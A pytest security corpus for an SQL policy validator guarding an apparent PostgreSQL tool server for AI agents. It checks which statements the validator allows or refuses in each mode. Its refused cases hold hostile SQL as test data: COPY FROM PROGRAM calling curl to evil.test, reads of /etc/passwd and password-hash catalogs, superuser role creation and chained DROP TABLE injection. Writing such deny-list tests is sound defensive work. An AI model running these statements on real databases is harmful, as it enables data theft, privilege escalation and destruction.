"""The SQL policy corpus — this file is the security specification.

Table-driven and asserting on the **stable error code**, not the message text, so a
reworded message does not break a test and a changed refusal reason does.

Every case here exists because it is a way the naive implementation is wrong. When a new
bypass is found, it becomes a row in this table before it becomes a fix.

No database, no MCP SDK, no fixtures — the whole file runs in milliseconds, which is the
point of keeping ``app/sql`` pure.
"""

from __future__ import annotations

import pytest

from app.exceptions import PostgresMCPError
from app.sql.policy import SqlPolicy, validate_read_query, validate_statement

READ_ONLY = SqlPolicy(read_only=True)
READ_WRITE = SqlPolicy(read_only=False, allow_dml=True)
FULL = SqlPolicy(read_only=False, allow_dml=True, allow_ddl=True)

pytestmark = pytest.mark.security


def refuse(sql: str, policy: SqlPolicy) -> PostgresMCPError:
    with pytest.raises(PostgresMCPError) as excinfo:
        validate_statement(sql, policy)
    return excinfo.value


# --- statements that must be allowed ---------------------------------------------------


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT 1",
        "SELECT * FROM users",
        "SELECT * FROM users WHERE id = 1",
        "SELECT 1;",  # a trailing semicolon is not a second statement
        "  SELECT 1  ",
        "SELECT a.id, b.id FROM a JOIN b ON a.id = b.id",  # duplicate column names
        "WITH recent AS (SELECT 1) SELECT * FROM recent",  # read-only CTE
        "SELECT count(*) FROM orders GROUP BY status HAVING count(*) > 1",
        "SELECT * FROM t1 UNION ALL SELECT * FROM t2",
        "SELECT 1 /* a comment with ; DROP TABLE t inside it */",
        "SELECT sum(total) OVER (PARTITION BY customer_id) FROM orders",
        "VALUES (1), (2)",
    ],
)
def test_reads_are_allowed(sql: str) -> None:
    validate_statement(sql, READ_ONLY)


@pytest.mark.parametrize(
    "sql",
    [
        "INSERT INTO t (a) VALUES (1)",
        "UPDATE t SET a = 1 WHERE id = 2",
        "DELETE FROM t WHERE id = 2",
        "INSERT INTO t (a) VALUES (1) RETURNING id",
    ],
)
def test_dml_allowed_only_when_writes_enabled(sql: str) -> None:
    assert refuse(sql, READ_ONLY).code == "read_only_violation"
    validate_statement(sql, READ_WRITE)


@pytest.mark.parametrize("sql", ["CREATE TABLE z (a int)", "ALTER TABLE z ADD b int", "DROP TABLE z"])
def test_ddl_requires_explicit_opt_in(sql: str) -> None:
    assert refuse(sql, READ_ONLY).code == "read_only_violation"
    assert refuse(sql, READ_WRITE).code == "dangerous_statement"
    validate_statement(sql, FULL)


# --- writes disguised as reads ---------------------------------------------------------
# The whole reason the classifier walks the entire AST instead of checking the root node.


@pytest.mark.parametrize(
    "sql",
    [
        # A SELECT root with an INSERT underneath.
        "WITH x AS (INSERT INTO t VALUES (1) RETURNING *) SELECT * FROM x",
        "WITH x AS (UPDATE t SET a = 1 RETURNING *) SELECT * FROM x",
        "WITH x AS (DELETE FROM t RETURNING *) SELECT * FROM x",
        # SELECT ... INTO creates a table.
        "SELECT id INTO archive FROM users",
        "SELECT id INTO TEMP archive FROM users",
    ],
)
def test_select_shaped_writes_are_refused_even_when_writes_enabled(sql: str) -> None:
    """A root-node check would wave all of these through.

    Refused even on a writable server: the write is invisible in the statement's shape,
    so it would evade any audit that records the statement kind.
    """
    assert refuse(sql, READ_ONLY).code == "read_only_violation"
    assert refuse(sql, READ_WRITE).code == "dangerous_statement"


@pytest.mark.parametrize(
    "sql",
    [
        "CREATE TABLE t AS SELECT * FROM users",
        "CREATE MATERIALIZED VIEW mv AS SELECT 1",
    ],
)
def test_create_as_select_is_a_write(sql: str) -> None:
    assert refuse(sql, READ_ONLY).code == "read_only_violation"
    assert refuse(sql, READ_WRITE).code == "dangerous_statement"


# --- multi-statement -------------------------------------------------------------------


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT 1; DROP TABLE users",
        "SELECT 1; SELECT 2",
        "INSERT INTO t VALUES (1); DELETE FROM t",
        "SELECT 1 ; ; DROP TABLE t",
    ],
)
def test_chained_statements_are_refused(sql: str) -> None:
    """asyncpg's ``execute()`` would run every statement in one of these strings.

    We never route user SQL through ``execute()`` (see ``app/db/execute.py``) and
    PostgreSQL's extended protocol refuses it too, so this is one of three independent
    layers.
    """
    assert refuse(sql, FULL).code == "invalid_sql"


# --- comments and whitespace cannot hide intent ----------------------------------------


@pytest.mark.parametrize(
    "sql",
    [
        "DROP TABLE /* comment */ users",
        "DROP/**/TABLE users",
        "-- leading comment\nDROP TABLE users",
        "\n\t DROP TABLE users \n",
        "drop table users",
        "DrOp TaBlE users",
    ],
)
def test_comments_and_casing_do_not_hide_a_drop(sql: str) -> None:
    """The reason classification is done on a parsed AST rather than with regexes."""
    assert refuse(sql, READ_ONLY).code in ("read_only_violation", "dangerous_statement")


# --- statements refused in every mode --------------------------------------------------


@pytest.mark.parametrize(
    "sql",
    [
        "TRUNCATE users",
        "GRANT ALL ON users TO bob",
        "REVOKE ALL ON users FROM bob",
        "COPY users TO '/tmp/out.csv'",
        "COPY users FROM PROGRAM 'curl http://evil.test'",
        "LOCK TABLE users IN ACCESS EXCLUSIVE MODE",
        "CALL some_procedure()",
    ],
)
def test_always_refused_even_with_every_flag_on(sql: str) -> None:
    assert refuse(sql, FULL).code == "dangerous_statement"


@pytest.mark.parametrize(
    "sql",
    [
        # These would switch off the session-level read-only guard the server relies on.
        "SET default_transaction_read_only = off",
        "SET search_path = evil",
        "RESET ALL",
        "DISCARD ALL",
        "SET TRANSACTION READ WRITE",
    ],
)
def test_session_state_changes_are_refused(sql: str) -> None:
    """Refused because they are the direct route to disabling the read-only guard."""
    assert refuse(sql, FULL).code == "dangerous_statement"


@pytest.mark.parametrize(
    "sql",
    [
        "VACUUM FULL users",
        "REINDEX TABLE users",
        "CLUSTER users",
        "ANALYZE users",
        "ALTER SYSTEM SET work_mem = '1GB'",
        "CHECKPOINT",
        "DO $$ BEGIN PERFORM 1; END $$",
        "LISTEN channel",
        "NOTIFY channel",
        "PREPARE p AS SELECT 1",
        "REFRESH MATERIALIZED VIEW mv",
    ],
)
def test_unmodelled_statements_fail_closed(sql: str) -> None:
    """These have no dedicated sqlglot node and arrive as ``exp.Command``.

    The allow-list refuses them without needing to enumerate each one, which is the
    property that makes gaps in the parser fail safely rather than open.
    """
    assert refuse(sql, FULL).code == "dangerous_statement"


# --- side-effecting functions ----------------------------------------------------------


@pytest.mark.parametrize(
    "function_call",
    [
        "pg_terminate_backend(1)",
        "pg_cancel_backend(1)",
        "pg_read_file('/etc/passwd')",
        "pg_ls_dir('/')",
        "lo_import('/etc/passwd')",
        "lo_export(1, '/tmp/x')",
        "nextval('s')",
        "setval('s', 1)",
        "pg_sleep(10000)",
        "pg_reload_conf()",
        "dblink_exec('conn', 'DROP TABLE t')",
    ],
)
def test_side_effecting_functions_are_refused(function_call: str) -> None:
    """PostgreSQL read-only transactions do **not** block these.

    ``SET TRANSACTION READ ONLY`` covers table writes, not side effects, so a read-only
    transaction will happily terminate another backend or read a server-side file. This
    deny-list is the only thing standing in front of that.
    """
    assert refuse(f"SELECT {function_call}", READ_ONLY).code == "dangerous_statement"
    # Also refused on a fully writable server: none of these is ever a legitimate
    # request from an AI agent.
    assert refuse(f"SELECT {function_call}", FULL).code == "dangerous_statement"


def test_dangerous_function_refused_when_nested_deep_in_the_tree() -> None:
    sql = "SELECT * FROM (SELECT pg_terminate_backend(pid) FROM pg_stat_activity) AS s"
    assert refuse(sql, READ_ONLY).code == "dangerous_statement"


# --- locking ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "sql",
    ["SELECT * FROM t FOR UPDATE", "SELECT * FROM t FOR SHARE", "SELECT * FROM t FOR NO KEY UPDATE"],
)
def test_row_locking_selects_are_refused(sql: str) -> None:
    assert refuse(sql, FULL).code == "dangerous_statement"


# --- schema restrictions ---------------------------------------------------------------


@pytest.mark.parametrize(
    "sql",
    [
        # Credential- and data-bearing catalogs, qualified or not. Unqualified access used
        # to pass, because only qualified references were checked and pg_catalog is on
        # every search_path.
        "SELECT * FROM pg_catalog.pg_authid",  # password hashes
        "SELECT rolpassword FROM pg_authid",
        "SELECT * FROM pg_catalog.pg_shadow",
        "SELECT passwd FROM pg_shadow",
        "SELECT * FROM pg_statistic",  # sampled values of every column
        "SELECT subconninfo FROM pg_subscription",
        "SELECT * FROM pg_user_mappings",
        "SELECT * FROM pg_largeobject",
        "SELECT * FROM pg_hba_file_rules",
        "SELECT * FROM pg_toast.pg_toast_2619",  # raw TOAST storage
    ],
)
def test_credential_and_data_bearing_catalogs_are_refused(sql: str) -> None:
    """Refused even with every other permission, because the role may be a superuser."""
    assert refuse(sql, READ_ONLY).code == "schema_not_allowed"
    assert refuse(sql, FULL).code == "schema_not_allowed"


@pytest.mark.parametrize(
    "sql",
    [
        # The production session's introspection, refused before although PostgreSQL
        # already filters information_schema by the role's privileges.
        "SELECT column_name FROM information_schema.columns WHERE table_name = 't'",
        "SELECT * FROM information_schema.tables",
        "SELECT * FROM pg_catalog.pg_class",
        "SELECT count(*) FROM pg_namespace WHERE nspname = 'backup'",
        "SELECT * FROM pg_stats WHERE tablename = 't'",  # privilege-filtered view
        "SELECT has_table_privilege('anon', 'public.t', 'SELECT')",
    ],
)
def test_catalog_metadata_is_readable_whatever_the_allowed_schemas(sql: str) -> None:
    """One rule for catalogs: metadata reads are allowed, qualified or not."""
    policy = SqlPolicy(read_only=True, allowed_schemas=("public",))
    validate_statement(sql, policy)
    validate_read_query(sql, policy)


@pytest.mark.parametrize(
    "sql",
    [
        "INSERT INTO pg_catalog.pg_class (relname) VALUES ('x')",
        "UPDATE information_schema.sql_features SET comments = 'x'",
        "CREATE TABLE information_schema.x (a int)",
        "CREATE TABLE pg_catalog.x (a int)",
        "DROP TABLE pg_catalog.pg_class",
    ],
)
def test_system_schemas_are_never_writable(sql: str) -> None:
    assert refuse(sql, FULL).code == "schema_not_allowed"


def test_allowed_schemas_restricts_qualified_references() -> None:
    policy = SqlPolicy(read_only=True, allowed_schemas=("public", "reporting"))
    validate_statement("SELECT * FROM public.users", policy)
    validate_statement("SELECT * FROM reporting.daily", policy)
    assert refuse("SELECT * FROM auth.users", policy).code == "schema_not_allowed"


def test_allowed_schemas_ignores_cte_names() -> None:
    """A CTE alias is not a schema-qualified table and must not be treated as one."""
    policy = SqlPolicy(read_only=True, allowed_schemas=("public",))
    validate_statement(
        "WITH auth AS (SELECT 1 AS x) SELECT * FROM auth",
        policy,
    )


# --- length and parse failures ---------------------------------------------------------


def test_over_length_sql_is_refused_before_parsing() -> None:
    policy = SqlPolicy(read_only=True, max_query_length=100)
    long_sql = "SELECT " + ", ".join(["1"] * 500)
    error = refuse(long_sql, policy)
    assert error.code == "query_too_long"


@pytest.mark.parametrize("sql", ["", "   ", "\n\t"])
def test_empty_sql_is_refused(sql: str) -> None:
    assert refuse(sql, READ_ONLY).code == "invalid_sql"


@pytest.mark.parametrize(
    "sql",
    [
        "not sql at all !!!",
        "SELECT FROM WHERE",
        "))) (((",
    ],
)
def test_unparseable_sql_fails_closed(sql: str) -> None:
    """Unparseable must mean refused.

    sqlglot does not model every PostgreSQL form, so treating "cannot analyse" as
    "probably fine" would turn every parser gap into a bypass.
    """
    assert refuse(sql, FULL).code == "invalid_sql"


def test_explain_must_go_through_the_explain_tool() -> None:
    """Raw EXPLAIN is refused so the ANALYZE option stays under server control.

    Accepting ``EXPLAIN (ANALYZE) ...`` as a string would let a caller execute a query
    through a tool that claims only to plan one — and EXPLAIN ANALYZE ignores every row
    limit, because the rows are consumed inside PostgreSQL.
    """
    for sql in ("EXPLAIN SELECT 1", "EXPLAIN ANALYZE SELECT 1", "EXPLAIN (ANALYZE, WAL) SELECT 1"):
        error = refuse(sql, READ_ONLY)
        assert error.code == "dangerous_statement"
        assert "explain_query" in error.message


# --- validate_read_query is stricter than validate_statement ---------------------------


def test_read_only_helper_refuses_writes_on_a_writable_server() -> None:
    """The analysis and counting paths must never write, whatever the server allows."""
    for sql in ("INSERT INTO t VALUES (1)", "UPDATE t SET a = 1", "DELETE FROM t"):
        with pytest.raises(PostgresMCPError) as excinfo:
            validate_read_query(sql, FULL)
        assert excinfo.value.code == "dangerous_statement"


def test_read_only_helper_allows_a_plain_select() -> None:
    validate_read_query("SELECT * FROM t WHERE id = 1", READ_ONLY)


# --- unicode and odd-but-legal input ---------------------------------------------------


def test_unicode_identifiers_are_accepted() -> None:
    validate_statement('SELECT * FROM "café"', READ_ONLY)


def test_deeply_nested_sql_does_not_crash_the_parser() -> None:
    """A recursion guard: deep nesting is a denial-of-service shape, not a query."""
    sql = "SELECT * FROM " + "(SELECT * FROM " * 200 + "t" + ")" * 200
    with pytest.raises(PostgresMCPError):
        validate_statement(sql, READ_ONLY)


# --- DDL: what "schema changes enabled" means ------------------------------------------
# One allow-list for the guard, database_info and the server instructions. The production
# session that drove this had DDL enabled and was still refused the RLS statements it
# needed, while DROP SCHEMA on a schema outside its allow-list went through.

DDL_PUBLIC = SqlPolicy(
    read_only=False, allow_dml=True, allow_ddl=True, allowed_schemas=("public",)
)


@pytest.mark.parametrize(
    "sql",
    [
        # Verbatim from the session, refused before as "ALTER is not a statement this
        # server supports".
        "alter table public._backup_alerts_20261102 enable row level security",
        "ALTER TABLE public.t DISABLE ROW LEVEL SECURITY",
        "ALTER TABLE IF EXISTS ONLY public.t ENABLE ROW LEVEL SECURITY;",
        'ALTER TABLE "public"."Mixed Case" ENABLE ROW LEVEL SECURITY',
        "ALTER TABLE public.t ENABLE TRIGGER notify_fanout",
        "ALTER TABLE public.t DISABLE TRIGGER USER",
        "ALTER TABLE public.t ADD COLUMN archived_at timestamptz",
        "ALTER TABLE public.t DROP COLUMN IF EXISTS archived_at",
        "ALTER TABLE public.t ADD CONSTRAINT t_positive CHECK (x > 0)",
        "ALTER TABLE public.t DROP CONSTRAINT t_positive",
        # Accepted before this change, kept so existing workflows do not break.
        "ALTER TABLE public.t ALTER COLUMN x TYPE bigint",
        "ALTER TABLE public.t ALTER COLUMN x SET NOT NULL",
        "ALTER TABLE public.t RENAME COLUMN x TO y",
        "ALTER TABLE public.t RENAME TO u",
        "ALTER INDEX public.i RENAME TO j",
        "ALTER VIEW public.v RENAME TO w",
        "CREATE TABLE public._backup_alerts (LIKE public.alerts)",
        "DROP TABLE public._backup_alerts",
    ],
)
def test_supported_ddl_is_accepted_when_ddl_is_enabled(sql: str) -> None:
    validate_statement(sql, DDL_PUBLIC)
    # ...and only then.
    assert refuse(sql, READ_WRITE).code == "dangerous_statement"
    assert refuse(sql, READ_ONLY).code == "read_only_violation"


@pytest.mark.parametrize(
    "sql",
    [
        # Never permitted, in any configuration.
        "ALTER ROLE anon SUPERUSER",
        "ALTER USER authenticator PASSWORD 'x'",
        "CREATE ROLE evil LOGIN SUPERUSER",
        "DROP ROLE anon",
        "ALTER SYSTEM SET fsync = off",
        "ALTER DEFAULT PRIVILEGES IN SCHEMA public GRANT SELECT ON TABLES TO anon",
        "ALTER TABLE public.t OWNER TO postgres",
        "ALTER SCHEMA public OWNER TO anon",
        "GRANT SELECT ON public.t TO anon",
        "REVOKE ALL ON SCHEMA public FROM anon, authenticated",
        "DROP DATABASE postgres",
        # ALTER forms outside the allow-list.
        "ALTER TABLE public.t FORCE ROW LEVEL SECURITY",
        "ALTER TABLE public.t DISABLE TRIGGER ALL",  # includes the FK enforcement triggers
        "ALTER TABLE public.t SET SCHEMA auth",
        "ALTER TABLE public.t SET UNLOGGED",
        "ALTER TABLE public.t SET (fillfactor = 50)",
        "ALTER TABLE public.t REPLICA IDENTITY FULL",
        "ALTER TABLE public.t ENABLE ROW LEVEL SECURITY, ADD COLUMN x int",
        "ALTER TABLE public.t ENABLE ROW LEVEL SECURITY extra",
        "ALTER TABLE public.t ENABLE TRIGGER a b",
        "ALTER SEQUENCE public.s RESTART",
        "ALTER FUNCTION public.f() SECURITY DEFINER",
    ],
)
def test_ddl_outside_the_allow_list_is_refused_even_with_ddl_enabled(sql: str) -> None:
    assert refuse(sql, DDL_PUBLIC).code in ("dangerous_statement", "invalid_sql")


@pytest.mark.parametrize(
    "sql",
    [
        "create schema if not exists backup",  # verbatim from the session: it succeeded
        "drop schema backup",  # ...and so did this
        "DROP SCHEMA auth CASCADE",  # the same hole, pointed at something that matters
        "CREATE SCHEMA pg_mine",
        "DROP SCHEMA information_schema",
        "ALTER TABLE auth.users ENABLE ROW LEVEL SECURITY",
        "ALTER TABLE auth.users DISABLE TRIGGER on_auth_user_created",
        "CREATE TABLE backup.alerts_20261102 AS SELECT * FROM public.alerts",
    ],
)
def test_ddl_cannot_reach_outside_the_allowed_schemas(sql: str) -> None:
    assert refuse(sql, DDL_PUBLIC).code == "schema_not_allowed"


def test_create_schema_is_allowed_when_the_schema_is_allowed() -> None:
    policy = SqlPolicy(
        read_only=False, allow_dml=True, allow_ddl=True, allowed_schemas=("public", "backup")
    )
    validate_statement("CREATE SCHEMA IF NOT EXISTS backup", policy)
    validate_statement("CREATE TABLE backup.alerts AS SELECT * FROM public.alerts", policy)
    validate_statement("DROP SCHEMA backup CASCADE", policy)


def test_create_schema_with_no_allow_list_still_refuses_system_names() -> None:
    validate_statement("CREATE SCHEMA scratch", FULL)
    assert refuse("CREATE SCHEMA pg_scratch", FULL).code == "schema_not_allowed"


def test_never_permitted_forms_say_so_rather_than_suggesting_ddl() -> None:
    """Enabling DDL does not help with these, so the message must not imply it would."""
    for sql in ("ALTER ROLE anon SUPERUSER", "ALTER TABLE t OWNER TO x", "ALTER SYSTEM SET a = 1"):
        assert "never permitted" in refuse(sql, DDL_PUBLIC).message


def test_ddl_summary_matches_the_guard() -> None:
    """database_info and the instructions render this; every ALTER form it names must be
    one the guard accepts."""
    from app.sql.policy import SUPPORTED_ALTER_FORMS, ddl_summary

    summary = ddl_summary(DDL_PUBLIC)
    assert summary["enabled"] is True
    assert summary["alter"] == list(SUPPORTED_ALTER_FORMS)
    assert "public" in str(summary["create_drop_schema"])
    assert ddl_summary(READ_WRITE)["enabled"] is False
    assert ddl_summary(READ_ONLY)["enabled"] is False
